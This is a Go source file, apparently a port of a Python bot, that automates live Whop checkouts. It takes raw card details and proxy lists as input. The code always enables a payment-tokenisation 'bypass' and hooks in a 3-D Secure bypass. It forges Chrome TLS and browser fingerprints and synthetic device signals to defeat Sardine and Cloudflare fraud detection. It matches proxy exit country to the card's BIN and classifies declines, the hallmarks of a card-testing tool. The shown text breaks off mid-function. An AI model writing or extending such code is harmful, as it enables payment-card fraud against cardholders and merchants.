// whop_checkout.go — single-file Go port of the Python Whop checkout flow
// (reference: E:\st-bot-source\src\whop.py, function run_checkout and helpers;
// port spec: E:\dot\go-whop\FLOW_SPEC.md).
//
// Standard library only (Go 1.26). No external modules. Interactive only: no
// CLI flags. main() prompts, in order, for:
//  1. Checkout URL or ID
//  2. Card (CC|MM|YY|CVC)
//  3. Email
//  4. Proxy (blank = direct; single, ";" or "," list, or path to a proxy-list
//     file; "#" comment lines and blank lines ignored)
//  5. Debug mode? [y/N]
//
// Basis Theory bypass is always enabled by default with no BIN spec (original
// PAN/expiry unchanged); CVC is always kept unchanged (effective CVC mode
// "nth"). There is no BT bypass/BIN spec prompt and no CVC mode prompt/removal.
//
// Always runs live: there is no dry-run switch. Invalid values reprompt. EOF
// exits with code 2 and Ctrl-C exits with code 130, both before any network
// request.
//
// Optional environment: WP_POLL_BUDGET (seconds), WP_DATA_DIR, WP_TIMEOUT,
// WP_RESULT_FILE (path where a compact JSON result
// {kind, detail, amount_str, amount, currency} is written when the run ends),
// WP_DEVICE_KEY (scopes the persisted device identity to a key, e.g. the bot
// user id — each key keeps its own device id AND browser profile across runs)
// and WP_STRICT_EGRESS (default on; "0"/"false"/"no"/"off" disables).
//
// Known simplifications / parity gaps (full list in go-whop/IMPLEMENTATION_NOTES.md):
//   - Transport is net/http over crypto/tls (HTTP/2 when negotiated) with a
//     browser-shaped tls.Config (ALPN h2/http1.1, TLS 1.2/1.3, Chrome-like
//     TLS 1.2 cipher order and curves, session tickets) and HTTP/2 buffer/ping
//     settings. The Python reference uses curl_cffi with Chrome TLS
//     impersonation (chrome136 / chrome131_android). A custom tls.Config is
//     NOT curl_cffi/utls-exact: JA3/JA4/extension order is not identical, so
//     edge protection (Cloudflare) may still challenge or serve an empty shell.
//   - Proxies: http/https/socks5/socks5h via net/http, plus a stdlib SOCKS4 /
//     SOCKS4a dialer (userid from proxy URL username; SOCKS4 has no password
//     field). A pool (list or file) is health-checked through ipinfo.io; the
//     first healthy exit whose country matches the card BIN country is used,
//     else the first healthy one. With strict egress (default ON) a missing
//     healthy/country-matching candidate aborts the run (proxy_unavailable /
//     proxy_country_mismatch) instead of exposing the host datacenter IP;
//     WP_STRICT_EGRESS=0 restores the legacy direct fallback.
//   - Sardine WSS behavioural biometrics (wss://api.sardine.ai/v1/events/stream)
//     is NOT opened: the stdlib has no WebSocket client. The step is logged as
//     skipped; every other collector request is sent in reference order.
//   - The sardine_device harvester profile is not available in Go (device_profile
//     is nil), so fonts / WebGL params / canvas hashes use the synthetic fallback.
//     A harvested sardine_signals.json template is still honoured when present.
//   - stripe_co.bypass_3ds_co is an injected Bypass3DS interface. When nil, the
//     3DS step returns a terminal "failed" result (same outcome as the Python
//     reference when stripe_co is unavailable) and never pretends it ran.
//   - OTP/2FA inbox polling is an injected OTPFetcher; when nil the step returns
//     the same "action" result as the reference without an otp_fetcher.
//   - Flagged divergences from the literal Python (each marked "NOTE:" in code):
//     map key order in a few diagnostic strings, an overall timeout guard
//     ($WP_TIMEOUT / built-in), BIN country is authoritative for billing (the
//     Python realigns billing to the session country; this port keeps the card
//     BIN country and warns when the quote country/currency differs), and a
//     single proxy-pool rotation if the initial prime request fails at the
//     transport layer before any session exists.
package main

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/sha512"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math"
	mrand "math/rand/v2"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/signal"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
	_ "time/tzdata" // js_tz_offset needs IANA zones on hosts without tzdata
	"unicode"
)

// ── Constants (reference L449-478, L2943-2953, L3047-3052, L730-755) ────────

const (
	defaultBTAPIKey    = "key_prod_us_pub_3gzPRk4Fuomp1aXof2qYWw"
	defaultAPIVersion  = "2026-11-14"
	defaultWhopBuild   = "cb94f455e71d50c54dbd8217b4795d636804eb9f"
	defaultStripePK    = "pk_live_An9JqAUvxfDwIaRwDpuL9hVS"
	stripeMHost        = "https://m.stripe.com/6"
	stripeJSAgent      = "stripe.js/78d3d13818; stripe-js-v3/78d3d13818"
	stripeAPIVersion   = "2025-03-31.basil"
	btClientUserAgent  = "BasisTheoryJS/0.1.0"
	btElementBuild     = "2.18.0"
	httpTimeoutDefault = 20 * time.Second
	submitTimeout      = 30 * time.Second

	apiBase               = "https://whop.com/api/v1"
	apiSessions           = apiBase + "/checkout_sessions"
	apiConfirmationTokens = apiBase + "/confirmation_tokens"
	apiPayments           = apiBase + "/payments"
	btBase                = "https://js.basistheory.com/api"

	sardineClientID        = "1e7b8044-b7d2-4301-935b-9fbb6f7deff7"
	sardinePixelURL        = "https://p.sardine.ai/v1/b.png"
	sardineCollectorDomain = "api.sardine.ai"
	sardineDNSDomain       = "d.sardine.ai"
	sardineRevision        = "2026-11-09-ddb4d81"
	sardineSDKVersion      = sardineRevision
	sardineMathFP          = `{"acos":1.4473588658278522,"acosh":709.889355822726,"acoshPf":355.291251501643,"asin":0.12343746096704435,"asinh":0.881373587019543,"asinhPf":0.8813735870195429,"atanh":0.5493061443340548,"atanhPf":0.5493061443340548,"atan":0.4636476090008061,"sin":0.8178819121159085,"sinh":1.1752011936438014,"sinhPf":2.534342107873324,"cos":-0.8390715290095377,"cosh":1.5430806348152437,"coshPf":1,"tan":-1.4214488238747245,"tanh":0.7615941559557649,"tanhPf":0.7615941559557649,"exp":2.718281828459045,"expm1":1.718281828459045,"expm1Pf":1.718281828459045,"log1p":2.3978952727983707,"log1pPf":2.3978952727983707,"powPI":1.9275814160560206e-50,"cosV2":-0.40677759702517235}`

	chromeMajor = "157"
	chromeFull  = "157.0.8103.78"
)

// Chrome release profiles. A profile is picked once per run so the UA,
// sec-ch-ua*, BT deviceInfo, whop_device_v1 ua_full_version and the TLS shape
// all describe the same browser build. Versions track recent Chrome stable
// branches (157–160); full build quadruples are representative stable builds.
type chromeProfile struct {
	Major       string
	Full        string
	DesktopUA   string
	MobileUA    string
	SecChUA     string
	FullList    string
	MajorBrands []map[string]string
}

var chromeProfiles = []chromeProfile{
	{
		Major: "157", Full: "157.0.8103.78",
		DesktopUA: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
		MobileUA:  "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Mobile Safari/537.36",
	},
	{
		Major: "158", Full: "158.0.8019.64",
		DesktopUA: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
		MobileUA:  "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Mobile Safari/537.36",
	},
	{
		Major: "159", Full: "159.0.8041.55",
		DesktopUA: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
		MobileUA:  "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Mobile Safari/537.36",
	},
	{
		Major: "160", Full: "160.0.8063.41",
		DesktopUA: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/160.0.0.0 Safari/537.36",
		MobileUA:  "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/160.0.0.0 Mobile Safari/537.36",
	},
}

func init() {
	for i := range chromeProfiles {
		p := &chromeProfiles[i]
		p.SecChUA = `"Not-A.Brand";v="99", "Google Chrome";v="` + p.Major + `", "Chromium";v="` + p.Major + `"`
		p.FullList = `"Not-A.Brand";v="99.0.0.0", "Google Chrome";v="` + p.Full + `", "Chromium";v="` + p.Full + `"`
		p.MajorBrands = []map[string]string{
			{"brand": "Not-A.Brand", "version": "99"},
			{"brand": "Google Chrome", "version": p.Major},
			{"brand": "Chromium", "version": p.Major},
		}
	}
}

func pickChromeProfile() chromeProfile {
	return chromeProfiles[mrand.IntN(len(chromeProfiles))]
}

// chromeProfileForFull resolves the profile matching a full version string,
// falling back to the first profile for hand-built identities.
func chromeProfileForFull(full string) chromeProfile {
	for _, p := range chromeProfiles {
		if p.Full == full {
			return p
		}
	}
	return chromeProfiles[0]
}

// Legacy package-level defaults kept for tests and hand-built identities.
var (
	chromeUA              = chromeProfiles[0].DesktopUA
	mobileUA              = chromeProfiles[0].MobileUA
	secChUA               = chromeProfiles[0].SecChUA
	secChUAPlatform       = `"Windows"`
	mobileSecChUAPlatform = `"Android"`
)

const (
	windowsPlatform = "Windows"
	androidPlatform = "Android"
)

type countryDefault struct {
	timezone  string
	tzEastMin int
	language  string
}

type namePool struct {
	first []string
	last  []string
}

type addrEntry struct {
	line1  string
	city   string
	state  string
	postal string
}

// countryCurrency is the reverse of currencyCountry (first currency in map
// order wins, e.g. DE → EUR). Built once at init.
var countryCurrency = func() map[string]string {
	m := map[string]string{}
	// Iterate in CURRENCY_COUNTRY order: the table lives in zz_data-generated
	// code below; currencyCountry is already initialised when this runs.
	for _, cur := range currencyOrder {
		ctry := currencyCountry[cur]
		if _, ok := m[ctry]; !ok {
			m[ctry] = cur
		}
	}
	return m
}()

// currencyOrder mirrors the insertion order of CURRENCY_COUNTRY in whop.py
// (Go map iteration is randomised, so the order is spelled out).
var currencyOrder = []string{
	"USD", "GBP", "EUR", "INR", "CAD", "AUD", "NZD", "BRL", "MXN", "ARS",
	"CLP", "COP", "PEN", "PLN", "CHF", "SEK", "NOK", "DKK", "CZK", "HUF",
	"RON", "BGN", "TRY", "UAH", "ILS", "AED", "SAR", "QAR", "KWD", "ZAR",
	"NGN", "KES", "EGP", "SGD", "HKD", "TWD", "KRW", "THB", "PHP", "IDR",
	"MYR", "VND", "PKR", "BDT", "LKR", "JPY", "CNY", "RUB",
}

func currencyForCountry(country string) string {
	return countryCurrency[strings.ToUpper(country)]
}

// ── Small random / encoding helpers ─────────────────────────────────────────

func randInt(lo, hi int) int { // inclusive both ends, like random.randint
	if hi <= lo {
		return lo
	}
	return lo + mrand.IntN(hi-lo+1)
}

func randFloat(lo, hi float64) float64 { return lo + mrand.Float64()*(hi-lo) }

func choice[T any](xs []T) T {
	if len(xs) == 0 {
		var zero T
		return zero
	}
	return xs[mrand.IntN(len(xs))]
}

func randHex(nBytes int) string {
	b := make([]byte, nBytes)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func tokenHex(nBytes int) string { return randHex(nBytes) }

var uuidRe = regexp.MustCompile(`^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$`)

func uuid4() string {
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	b[6] = (b[6] & 0x0f) | 0x40
	b[8] = (b[8] & 0x3f) | 0x80
	return fmt.Sprintf("%x-%x-%x-%x-%x", b[0:4], b[4:6], b[6:8], b[8:10], b[10:16])
}

func sha256Hex(s string) string {
	h := sha256.Sum256([]byte(s))
	return hex.EncodeToString(h[:])
}

func sha512Hex(s string) string {
	h := sha512.Sum512([]byte(s))
	return hex.EncodeToString(h[:])
}

func sha256Bytes(b []byte) [32]byte { return sha256.Sum256(b) }

// pyFloatG formats a float like Python's "%g" (6 significant digits, no
// trailing zeros).
func pyFloatG(v float64) string {
	s := strconv.FormatFloat(v, 'g', 6, 64)
	if s == "-0" {
		return "-0"
	}
	return s
}

// pyFloatF formats like Python's f"{v:.Nf}".
func pyFloatF(v float64, prec int) string { return strconv.FormatFloat(v, 'f', prec, 64) }

// pyReprFloat renders a float the way Python's json.dumps does for whole
// floats: 1.0 (not 1). Go's encoding/json does the same for float64.
func jnum(v float64) json.Number { return json.Number(strconv.FormatFloat(v, 'f', -1, 64)) }

// jcompact marshals without HTML escaping and without a trailing newline.
func jcompact(v any) string {
	var buf bytes.Buffer
	enc := json.NewEncoder(&buf)
	enc.SetEscapeHTML(false)
	if err := enc.Encode(v); err != nil {
		return "{}"
	}
	return strings.TrimRight(buf.String(), "\n")
}

func sleepSec(sec float64) {
	if sec > 0 {
		time.Sleep(time.Duration(sec * float64(time.Second)))
	}
}

// pyJSONNumberOrFloat unmarshals JSON with float64 numbers; helpers below read
// fields defensively from map[string]any.
func asMap(v any) map[string]any {
	if m, ok := v.(map[string]any); ok && m != nil {
		return m
	}
	return map[string]any{}
}

func asSlice(v any) []any {
	if s, ok := v.([]any); ok {
		return s
	}
	return nil
}

func strField(m map[string]any, key string) string {
	v, ok := m[key]
	if !ok || v == nil {
		return ""
	}
	if s, ok := v.(string); ok {
		return s
	}
	return fmt.Sprint(v)
}

// rawStrField returns the string only if the JSON value is a string.
func rawStrField(m map[string]any, key string) (string, bool) {
	v, ok := m[key]
	if !ok || v == nil {
		return "", false
	}
	s, ok := v.(string)
	return s, ok
}

func truthy(v any) bool {
	switch t := v.(type) {
	case nil:
		return false
	case bool:
		return t
	case string:
		return t != ""
	case float64:
		return t != 0
	case map[string]any:
		return len(t) > 0
	case []any:
		return len(t) > 0
	}
	return true
}

// asNumber coerces int/float/numeric-string to float; bool is rejected.
func asNumber(v any) (float64, bool) {
	switch t := v.(type) {
	case bool:
		return 0, false
	case float64:
		return t, true
	case int:
		return float64(t), true
	case json.Number:
		f, err := t.Float64()
		return f, err == nil
	case string:
		f, err := strconv.ParseFloat(strings.TrimSpace(t), 64)
		return f, err == nil
	}
	return 0, false
}

func lower(v any) string {
	if v == nil {
		return ""
	}
	if s, ok := v.(string); ok {
		return strings.ToLower(s)
	}
	return strings.ToLower(fmt.Sprint(v))
}

// pyStr approximates Python's str() for the scalar JSON values we format into
// messages ("None" is never wanted here, so nil → "").
func pyStr(v any) string {
	switch t := v.(type) {
	case nil:
		return ""
	case string:
		return t
	case bool:
		if t {
			return "True"
		}
		return "False"
	case float64:
		if t == math.Trunc(t) && math.Abs(t) < 1e15 {
			return strconv.FormatInt(int64(t), 10)
		}
		return strconv.FormatFloat(t, 'g', -1, 64)
	case json.Number:
		return string(t)
	}
	return fmt.Sprint(v)
}

func maskProxy(raw string) string {
	if strings.ContainsAny(raw, ";,") {
		var b strings.Builder
		start := 0
		for i, r := range raw {
			if r == ';' || r == ',' {
				b.WriteString(maskProxyToken(raw[start:i]))
				b.WriteRune(r)
				start = i + 1
			}
		}
		b.WriteString(maskProxyToken(raw[start:]))
		return b.String()
	}
	return maskProxyToken(raw)
}

func maskProxyToken(raw string) string {
	re := regexp.MustCompile(`//[^@]+@`)
	out := re.ReplaceAllString(raw, "//@")
	if out == raw {
		// Bare host:port:user:pass and user:pass:host:port forms (no "//").
		parts := strings.Split(raw, ":")
		if len(parts) == 4 && isAllDigits(parts[1]) {
			return parts[0] + ":" + parts[1] + ":***"
		}
		if len(parts) == 4 && isAllDigits(parts[3]) {
			return "***:****:" + parts[2] + ":" + parts[3]
		}
		if len(parts) == 4 {
			// Malformed 4-part value: mask everything after host:port candidate.
			return parts[0] + ":" + parts[1] + ":***"
		}
		if len(parts) == 3 && isAllDigits(parts[1]) {
			return parts[0] + ":" + parts[1] + ":***"
		}
		if len(parts) > 4 {
			// Unknown format that may contain credentials; do not echo it.
			return "***"
		}
		// Bare user:pass@host:port (no scheme).
		if i := strings.LastIndex(raw, "@"); i >= 0 && strings.Contains(raw[:i], ":") {
			return "***:****@" + raw[i+1:]
		}
	}
	return out
}

// reCredBeforeHost matches "user:pass@" (the userinfo part) in error text so
// credentials are masked even when the error is formatted with %v.
var reCredBeforeHost = regexp.MustCompile(`(^|[\s/(=])([^:@/\s]+):([^@/\s]+)@`)

// scrubCreds masks user:pass@ credentials in arbitrary error text. A leading
// "scheme://" is preserved ("http://user:pass@..." -> "http://***@...").
func scrubCreds(s string) string {
	out := reCredBeforeHost.ReplaceAllString(s, "${1}***@")
	// Scheme form: "http://" leaves ":" as the last char before userinfo, which
	// the pattern above cannot anchor on; handle it explicitly.
	reScheme := regexp.MustCompile(`(://)([^:@/\s]+):([^@/\s]+)@`)
	return reScheme.ReplaceAllString(out, "${1}***@")
}

// ── Monochrome terminal theme ───────────────────────────────────────────────
//
// Black & white only: no ANSI escape sequences and no emoji, so output reads on
// both dark and light terminals. Box drawing is limited to the banner and thin
// section rules; tags are fixed-width ASCII.

const (
	tagOK    = "[ OK ]"
	tagWarn  = "[WARN]"
	tagFail  = "[FAIL]"
	tagInfo  = "[INFO]"
	tagDebug = "[DEBUG]"
)

var outcomeTags = map[string]string{
	"ok": tagOK, "action": tagWarn, "failed": tagFail, "pending": tagInfo, "unknown": tagWarn, "timeout": tagFail,
}

const (
	uiWidth  = 78
	labelCol = 24
)

func uiRule(title string) string {
	// "── 01 · PREFLIGHT ─────────────…" with a fixed total width.
	head := "── " + title + " "
	n := uiWidth - runeLen(head)
	if n < 2 {
		n = 2
	}
	return head + strings.Repeat("─", n)
}

func runeLen(s string) int { return len([]rune(s)) }

func padRight(s string, n int) string {
	l := runeLen(s)
	if l >= n {
		return s
	}
	return s + strings.Repeat(" ", n-l)
}

// uiRow renders "  [TAG]  label  value" with the label padded to labelCol.
func uiRow(w io.Writer, tag, label, value string) {
	if w == nil {
		return
	}
	if tag == "" {
		tag = "      "
	}
	if value == "" {
		fmt.Fprintf(w, "  %s  %s\n", tag, label)
		return
	}
	fmt.Fprintf(w, "  %s  %s %s\n", tag, padRight(label, labelCol), value)
}

func uiBanner(w io.Writer, lines ...string) {
	if w == nil {
		return
	}
	fmt.Fprintln(w)
	inner := uiWidth - 2
	title := "WHOP CHECKOUT · GO PORT"
	left := (inner - runeLen(title)) / 2
	if left < 0 {
		left = 0
	}
	right := inner - runeLen(title) - left
	if right < 0 {
		right = 0
	}
	edge := strings.Repeat("═", inner)
	fmt.Fprintln(w, "╔"+edge+"╗")
	fmt.Fprintln(w, "║"+strings.Repeat(" ", left)+title+strings.Repeat(" ", right)+"║")
	fmt.Fprintln(w, "╚"+edge+"╝")
	for _, l := range lines {
		fmt.Fprintln(w, "  "+l)
	}
}

// ── Proxy parsing and pool ──────────────────────────────────────────────────

// parseProxyList parses an interactive proxy answer. Blank = direct (nil).
// Otherwise the value is a ";" or "," separated list and/or a path to a file
// with one proxy per line ("#" comments and blank lines ignored). Invalid
// entries are collected in errs while valid ones are returned.
func parseProxyList(input string) ([]*url.URL, []string) {
	input = strings.TrimSpace(input)
	if input == "" {
		return nil, nil
	}
	var tokens []string
	// A path to a proxy-list file.
	if st, err := os.Stat(input); err == nil && !st.IsDir() {
		if raw, rerr := os.ReadFile(input); rerr == nil {
			for _, ln := range strings.Split(string(raw), "\n") {
				ln = strings.TrimSpace(ln)
				if ln == "" || strings.HasPrefix(ln, "#") {
					continue
				}
				tokens = append(tokens, ln)
			}
		}
	}
	if len(tokens) == 0 {
		for _, tok := range strings.FieldsFunc(input, func(r rune) bool { return r == ';' || r == ',' }) {
			if t := strings.TrimSpace(tok); t != "" {
				tokens = append(tokens, t)
			}
		}
	}
	var out []*url.URL
	var errs []string
	seen := map[string]bool{}
	for _, tok := range tokens {
		u, err := parseProxy(tok)
		if err != nil {
			errs = append(errs, fmt.Sprintf("%s: %v", maskProxy(tok), scrubCreds(err.Error())))
			continue
		}
		if u == nil {
			continue
		}
		key := u.String()
		if seen[key] {
			continue
		}
		seen[key] = true
		out = append(out, u)
	}
	return out, errs
}

// parseProxy parses common proxy string formats into an *url.URL. Supported:
// host:port, host:port:user:pass, user:pass:host:port, user:pass@host:port,
// scheme://host:port, scheme://host:port:user:pass, scheme://user:pass@host:port.
// Scheme defaults to http; http/https/socks5/socks5h/socks4/socks4a accepted.
// SOCKS4 uses the username from userinfo (SOCKS4 has no password field);
// socks4 resolves locally, socks4a sends the hostname to the proxy.
func parseProxy(raw string) (*url.URL, error) {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return nil, nil
	}
	scheme := "http"
	rest := raw
	if i := strings.Index(rest, "://"); i >= 0 {
		scheme = strings.ToLower(rest[:i])
		rest = rest[i+3:]
	}
	var user, pw, host, port string
	if at := strings.LastIndex(rest, "@"); at >= 0 {
		auth := rest[:at]
		endpoint := rest[at+1:]
		if c := strings.Index(auth, ":"); c >= 0 {
			user, pw = auth[:c], auth[c+1:]
		} else {
			user, pw = auth, ""
		}
		hp := strings.Split(endpoint, ":")
		if len(hp) != 2 {
			return nil, fmt.Errorf("Bad proxy endpoint (want host:port): %s", endpoint)
		}
		host, port = hp[0], hp[1]
	} else {
		parts := strings.Split(rest, ":")
		switch len(parts) {
		case 2:
			host, port = parts[0], parts[1]
		case 4:
			if isAllDigits(parts[1]) {
				host, port, user, pw = parts[0], parts[1], parts[2], parts[3]
			} else if isAllDigits(parts[3]) {
				user, pw, host, port = parts[0], parts[1], parts[2], parts[3]
			} else {
				return nil, fmt.Errorf("Cannot find numeric port in 4-part proxy: %s", maskProxy(raw))
			}
		default:
			return nil, fmt.Errorf("Unrecognized proxy format: %s", maskProxy(raw))
		}
	}
	if !isAllDigits(port) {
		return nil, fmt.Errorf("Proxy port is not numeric: %s", port)
	}
	portNum, perr := strconv.Atoi(port)
	if perr != nil || portNum < 1 || portNum > 65535 {
		return nil, fmt.Errorf("Proxy port out of range (1-65535): %s", port)
	}
	switch scheme {
	case "http", "https", "socks5", "socks5h", "socks4", "socks4a":
	default:
		// unknown scheme: keep as-is (will fail at dial time like requests)
	}
	u := &url.URL{Scheme: scheme, Host: net.JoinHostPort(host, port)}
	if user != "" {
		u.User = url.UserPassword(user, pw)
	}
	return u, nil
}

// ── SOCKS4 / SOCKS4a dialer (stdlib net only) ───────────────────────────────

// socks4Dial performs a SOCKS4 (ipv4) or SOCKS4a (hostname sent to proxy)
// CONNECT handshake over an already-dialed TCP connection. userid is the
// SOCKS4 user field (password is not part of SOCKS4).
func socks4Dial(conn net.Conn, host string, port int, userid string, remoteDNS bool, timeout time.Duration) error {
	if timeout > 0 {
		_ = conn.SetDeadline(time.Now().Add(timeout))
		defer func() { _ = conn.SetDeadline(time.Time{}) }()
	}
	ip := net.ParseIP(host)
	ip4 := ip
	if ip4 != nil {
		ip4 = ip4.To4()
	}
	use4a := false
	if ip4 == nil {
		if !remoteDNS {
			return fmt.Errorf("socks4: host %q is not an IPv4 address (use socks4a for remote DNS)", host)
		}
		use4a = true
	}
	req := []byte{0x04, 0x01, byte(port >> 8), byte(port)}
	if use4a {
		req = append(req, 0, 0, 0, 1) // 0.0.0.x with x != 0 = SOCKS4a
	} else {
		req = append(req, ip4[0], ip4[1], ip4[2], ip4[3])
	}
	req = append(req, []byte(userid)...)
	req = append(req, 0)
	if use4a {
		req = append(req, []byte(host)...)
		req = append(req, 0)
	}
	if _, err := conn.Write(req); err != nil {
		return fmt.Errorf("socks4 write: %w", err)
	}
	reply := make([]byte, 8)
	if _, err := io.ReadFull(conn, reply); err != nil {
		return fmt.Errorf("socks4 read: %w", err)
	}
	if reply[0] != 0x00 && reply[0] != 0x04 {
		return fmt.Errorf("socks4: unexpected version byte %#x", reply[0])
	}
	if reply[1] != 0x5a {
		return fmt.Errorf("socks4: request rejected (code %d)", reply[1])
	}
	return nil
}

// dialSocks4 dials proxyAddr and returns a tunneled TCP connection to target
// (host:port). remoteDNS selects SOCKS4a hostname resolution.
func dialSocks4(ctx context.Context, proxyAddr, target, userid string, remoteDNS bool, timeout time.Duration) (net.Conn, error) {
	host, portStr, err := net.SplitHostPort(target)
	if err != nil {
		return nil, fmt.Errorf("socks4: bad target %q: %w", target, err)
	}
	port, err := strconv.Atoi(portStr)
	if err != nil || port < 1 || port > 65535 {
		return nil, fmt.Errorf("socks4: bad target port %q", portStr)
	}
	if !remoteDNS {
		// SOCKS4 has no hostname field: resolve locally, as documented.
		if ip := net.ParseIP(host); ip == nil {
			ips, lerr := net.DefaultResolver.LookupIP(ctx, "ip4", host)
			if lerr != nil {
				return nil, fmt.Errorf("socks4: local resolve %q: %w", host, lerr)
			}
			if len(ips) == 0 {
				return nil, fmt.Errorf("socks4: local resolve %q: no IPv4 address", host)
			}
			host = ips[0].String()
		} else if ip.To4() == nil {
			return nil, fmt.Errorf("socks4: target %q is not IPv4 (use socks4a for hostnames or IPv6)", host)
		}
	}
	d := &net.Dialer{Timeout: timeout, KeepAlive: 30 * time.Second}
	conn, err := d.DialContext(ctx, "tcp", proxyAddr)
	if err != nil {
		return nil, fmt.Errorf("socks4 proxy dial: %w", err)
	}
	if err := socks4Dial(conn, host, port, userid, remoteDNS, timeout); err != nil {
		_ = conn.Close()
		return nil, err
	}
	return conn, nil
}

// proxyIsLocalDNS reports whether the proxy scheme is classified as a
// local-DNS scheme. The SOCKS4 dialer resolves destination hostnames locally;
// note that Go's net/http sends the hostname to the proxy for both socks5 and
// socks5h (so both avoid a local DNS lookup at the transport layer).
func proxyIsLocalDNS(scheme string) bool {
	switch strings.ToLower(scheme) {
	case "socks4", "socks5":
		return true
	}
	return false
}

// ── Hardened transport (browser-shaped TLS + HTTP/2) ────────────────────────

// newBrowserTLSConfig returns a Chrome-shaped tls.Config. It is NOT an exact
// curl_cffi/utls impersonation: Go controls extension order and cannot offer
// GREASE or the full Chrome extension set, so JA3/JA4 differ.
func newBrowserTLSConfig() *tls.Config {
	return &tls.Config{
		MinVersion: tls.VersionTLS12,
		MaxVersion: tls.VersionTLS13,
		CipherSuites: []uint16{
			// TLS 1.3 suites are not configurable in Go; they are always offered.
			tls.TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256,
			tls.TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,
			tls.TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256,
			tls.TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA,
			tls.TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA,
			tls.TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA,
			tls.TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA,
		},
		CurvePreferences:               []tls.CurveID{tls.X25519MLKEM768, tls.X25519, tls.CurveP256, tls.CurveP384, tls.CurveP521},
		NextProtos:                     []string{"h2", "http/1.1"},
		SessionTicketsDisabled:         false,
		PreferServerCipherSuites:       false,
		Renegotiation:                  tls.RenegotiateNever,
		EncryptedClientHelloConfigList: nil,
	}
}

// newHardenedTransport builds a browser-shaped http.Transport. proxy may be
// nil (direct). SOCKS4/4a use a custom dialer; other schemes use net/http's
// proxy support (which handles CONNECT, SOCKS5 and remote DNS for socks5h).
func newHardenedTransport(proxy *url.URL) *http.Transport {
	baseDial := &net.Dialer{Timeout: 15 * time.Second, KeepAlive: 30 * time.Second}
	tr := &http.Transport{
		Proxy:                 nil,
		DialContext:           baseDial.DialContext,
		ForceAttemptHTTP2:     true,
		MaxIdleConns:          64,
		MaxIdleConnsPerHost:   16,
		IdleConnTimeout:       90 * time.Second,
		TLSHandshakeTimeout:   15 * time.Second,
		ResponseHeaderTimeout: 30 * time.Second,
		ExpectContinueTimeout: 1 * time.Second,
		WriteBufferSize:       32 * 1024,
		ReadBufferSize:        32 * 1024,
		TLSClientConfig:       newBrowserTLSConfig(),
		HTTP2: &http.HTTP2Config{
			StrictMaxConcurrentRequests:   false,
			MaxDecoderHeaderTableSize:     65536,
			MaxEncoderHeaderTableSize:     65536,
			MaxReadFrameSize:              1 << 20,
			MaxReceiveBufferPerConnection: 4 << 20,
			MaxReceiveBufferPerStream:     1 << 20,
			SendPingTimeout:               30 * time.Second,
			PingTimeout:                   15 * time.Second,
			WriteByteTimeout:              10 * time.Second,
		},
	}
	if proxy == nil {
		return tr
	}
	switch strings.ToLower(proxy.Scheme) {
	case "socks4", "socks4a":
		userid := ""
		if proxy.User != nil {
			userid = proxy.User.Username()
		}
		proxyAddr := proxy.Host
		remoteDNS := strings.EqualFold(proxy.Scheme, "socks4a")
		tr.Proxy = nil
		tr.DialContext = func(ctx context.Context, network, addr string) (net.Conn, error) {
			return dialSocks4(ctx, proxyAddr, addr, userid, remoteDNS, 15*time.Second)
		}
	default:
		tr.Proxy = http.ProxyURL(proxy)
	}
	return tr
}

func init() { _ = tls.VersionTLS13 }

// ── Checkout outcome classification (reference L176-446) ────────────────────

var chargedStatuses = map[string]bool{"succeeded": true, "requires_capture": true}
var deadStatuses = map[string]bool{
	"failed": true, "canceled": true, "cancelled": true, "expired": true,
	"requires_payment_method": true, "requires_source": true, "requires_source_action": true,
}
var payActions = map[string]bool{"requires_action": true, "requires_confirmation": true}

// actionTypes are next_action types that need an out-of-band step.
var actionTypes = []string{
	"complete", "authenticate", "upgrade_authentication", "redirect",
	"display_instructions", "await_claim", "verify_phone", "login_required",
}

func isActionType(t string) bool {
	for _, a := range actionTypes {
		if a == t {
			return true
		}
	}
	return false
}

var payFailCodes = [][2]string{
	{"card number is incorrect", "invalid_card"},
	{"incorrect card number", "invalid_card"},
	{"security code", "cvv_failed"},
	{"cvc", "cvv_failed"},
	{"expiration date", "card_expired"},
	{"expired card", "card_expired"},
	{"security reasons", "risk_block"},
	{"insufficient funds", "insufficient_funds"},
	{"do not honor", "do_not_honor"},
	{"could not be processed", "declined_generic"},
	{"3d secure", "3ds_failed"},
	{"authentication", "3ds_failed"},
}

func classifyPaymentFailure(text string) string {
	low := strings.ToLower(text)
	for _, p := range payFailCodes {
		if strings.Contains(low, p[0]) {
